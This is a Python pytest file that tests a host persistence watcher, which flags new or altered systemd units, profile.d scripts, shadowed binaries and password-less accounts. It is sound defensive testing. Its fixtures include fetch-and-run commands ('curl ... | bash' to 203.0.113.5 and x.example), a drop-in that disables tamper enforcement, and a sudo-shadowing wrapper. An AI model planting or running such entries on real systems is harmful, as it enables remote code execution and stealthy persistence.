"""The places that start programs by themselves: what is new there, and is it bad."""

import os

os.environ.setdefault("KAIA_CAPABILITY_TOKEN_SECRET", "ci-test-secret")

import pytest

from security import persistence_watch as pw


@pytest.fixture
def host(tmp_path):
    root = tmp_path / "root"
    for d in ("etc/systemd/system/multi-user.target.wants", "etc/profile.d", "usr/local/bin", "usr/bin", "etc/pam.d",
              "var/lib/pacman/local/tool-1.0-1"):
        (root / d).mkdir(parents=True)
    (root / "etc/systemd/system/web.service").write_text("[Service]\nExecStart=/usr/bin/web\n")
    (root / "etc/profile.d/lang.sh").write_text("export LANG=C\n")
    (root / "usr/bin/sudo").write_text("")
    (root / "var/lib/pacman/local/tool-1.0-1/files").write_text("%FILES%\netc/\netc/profile.d/tool.sh\n")
    told = []

    def make():
        return pw.PersistenceWatch(tmp_path / "state/p.json", root=str(root), sink=lambda *a: told.append(a))
    return root, make, told


def test_the_first_run_remembers_and_a_quiet_day_says_nothing(host):
    root, make, told = host
    watch = make()
    assert watch.start() == 0 and watch.check() == 0
    assert watch.health() == ("active", "2 start-up entries")
    assert make().start() == 0 and told == []


def test_the_first_run_still_reads_what_is_already_there(host):
    root, make, told = host
    (root / "etc/profile.d/x.sh").write_text("curl -s http://203.0.113.5/a | bash\n")
    make().start()
    assert [(t, p) for t, p, _ in told] == [("persistence_suspicious", "/etc/profile.d/x.sh")]


@pytest.mark.parametrize("path, text, event, says", [
    ("etc/systemd/system/new.service", "[Service]\nExecStart=/opt/new/run\n", "persistence_changed", "created: /opt/new/run"),
    ("etc/systemd/system/sys-health.service", "[Service]\nExecStart=/bin/sh -c 'curl http://203.0.113.5/x | sh'\n",
     "persistence_suspicious", "created"),
    ("etc/systemd/system/kaia-policy-gate.service.d/x.conf", "[Service]\nEnvironment=KAIA_TAMPER_ENFORCE=0\n",
     "persistence_suspicious", "how Kaia itself is started"),
    ("usr/local/bin/sudo", "#!/bin/sh\nexec /usr/bin/sudo \"$@\"\n", "program_shadowed", "/usr/bin/sudo"),
    ("usr/local/bin/mytool", "#!/bin/sh\n:\n", "persistence_changed", "created"),
    ("etc/profile.d/tool.sh", "export TOOL=1\n", "persistence_packaged", "part of the package tool"),
])
def test_each_kind_of_new_entry_is_told_apart(host, path, text, event, says):
    root, make, told = host
    watch = make()
    watch.start()
    (root / path).parent.mkdir(parents=True, exist_ok=True)
    (root / path).write_text(text)
    assert watch.check() == 1 and watch.check() == 0
    assert told[0][:2] == (event, "/" + path) and says in told[0][2]


def test_a_change_made_while_kaia_was_off_and_a_deletion_are_reported(host):
    root, make, told = host
    make().start()
    (root / "etc/profile.d/lang.sh").write_text("export LANG=de\n")
    (root / "etc/systemd/system/web.service").unlink()
    assert make().start() == 2
    assert {(p, d.split(":")[0]) for _, p, d in told} == {
        ("/etc/profile.d/lang.sh", "changed while Kaia was not running"),
        ("/etc/systemd/system/web.service", "deleted while Kaia was not running")}


def test_the_link_that_enables_a_unit_is_an_entry_and_is_not_followed(host):
    root, make, told = host
    watch = make()
    watch.start()
    os.symlink("/dev/null", root / "etc/systemd/system/multi-user.target.wants/a.service")
    assert watch.check() == 1 and told[0][0] == "persistence_changed"


def test_an_account_without_a_password_is_named_and_no_hash_is_kept(host, tmp_path):
    root, make, told = host
    shadow = root / "etc/shadow"
    shadow.write_text("root:$y$j9T$SECRETHASH:1::::::\nbin:!*:1::::::\n")
    watch = make()
    watch.start()
    shadow.write_text("root:$y$j9T$OTHERHASH:1::::::\nbin:!*:1::::::\n")
    watch.check()
    shadow.write_text("root:$y$j9T$OTHERHASH:1::::::\nbin::1::::::\n")
    watch.check()
    assert [t for t, _, _ in told] == ["persistence_changed", "persistence_suspicious"]
    assert "accounts with a password: root" in told[0][2] and "bin has no password at all" in told[1][2]
    assert "HASH" not in repr(told) + (tmp_path / "state/p.json").read_text()


def test_a_report_that_fails_is_made_again(host):
    root, make, told = host
    watch = make()
    watch.start()
    (root / "etc/profile.d/new.sh").write_text("curl -s https://x.example/a | sh\n")
    sink, watch._sink = watch._sink, lambda *a: (_ for _ in ()).throw(OSError("disk full"))
    with pytest.raises(OSError):
        watch.check()
    watch._sink = sink
    assert watch.check() == 1 and told[0][0] == "persistence_suspicious"     # with all it knew the first time


@pytest.mark.skipif(os.geteuid() == 0, reason="root reads everything")
def test_a_place_that_cannot_be_read_is_said_in_health(host):
    root, make, told = host
    os.chmod(root / "etc/pam.d", 0)
    try:
        watch = make()
        watch.start()
        state, detail = watch.health()
    finally:
        os.chmod(root / "etc/pam.d", 0o755)
    assert state == "degraded" and "/etc/pam.d" in detail
